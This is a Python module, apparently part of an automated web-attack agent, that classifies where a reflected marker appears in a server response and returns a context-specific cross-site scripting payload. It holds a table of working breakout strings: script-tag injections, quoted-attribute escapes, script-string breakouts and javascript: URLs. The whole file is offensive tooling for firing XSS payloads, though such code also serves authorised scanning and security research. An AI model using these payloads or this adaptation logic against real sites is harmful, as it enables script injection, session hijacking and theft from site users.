"""Context-aware payload adaptation (R-ARC-03).

Before firing an XSS payload the agent inspects *where* its probe landed in the response:
HTML text, a double/single-quoted attribute, inside a <script> block, or a URL context.
The breakout differs per context, so a single payload sprayed everywhere is both noisy and
ineffective. This returns the right breakout prefix for a reflected marker.
"""
from __future__ import annotations

import re
from enum import Enum


class Context(str, Enum):
    HTML_TEXT = "html_text"
    DOUBLE_QUOTED_ATTR = "double_quoted_attr"
    SINGLE_QUOTED_ATTR = "single_quoted_attr"
    SCRIPT_STRING = "script_string"
    URL = "url"
    UNKNOWN = "unknown"


def classify(response_body: str, marker: str) -> Context:
    idx = response_body.find(marker)
    if idx == -1:
        return Context.UNKNOWN
    window = response_body[max(0, idx - 120):idx]
    last_lt = window.rfind("<")
    last_gt = window.rfind(">")
    inside_tag = last_lt > last_gt
    if re.search(r"<script[^>]*>[^<]*$", window, re.IGNORECASE):
        return Context.SCRIPT_STRING
    if inside_tag:
        attr = re.search(r'=\s*(["\'])(?:[^"\']*)$', window)
        if attr:
            return Context.DOUBLE_QUOTED_ATTR if attr.group(1) == '"' else Context.SINGLE_QUOTED_ATTR
    if re.search(r'(href|src)\s*=\s*["\']?[^"\']*$', window, re.IGNORECASE):
        return Context.URL
    return Context.HTML_TEXT


# Breakout prefix to escape each context back into executable script. {cb} is the callback snippet.
BREAKOUTS = {
    Context.HTML_TEXT: "<script>{cb}</script>",
    Context.DOUBLE_QUOTED_ATTR: '"><script>{cb}</script>',
    Context.SINGLE_QUOTED_ATTR: "'><script>{cb}</script>",
    Context.SCRIPT_STRING: "';{cb};//",
    Context.URL: "javascript:{cb}",
    Context.UNKNOWN: "<script>{cb}</script>",
}


def payload_for(context: Context, callback_js: str) -> str:
    return BREAKOUTS[context].format(cb=callback_js)
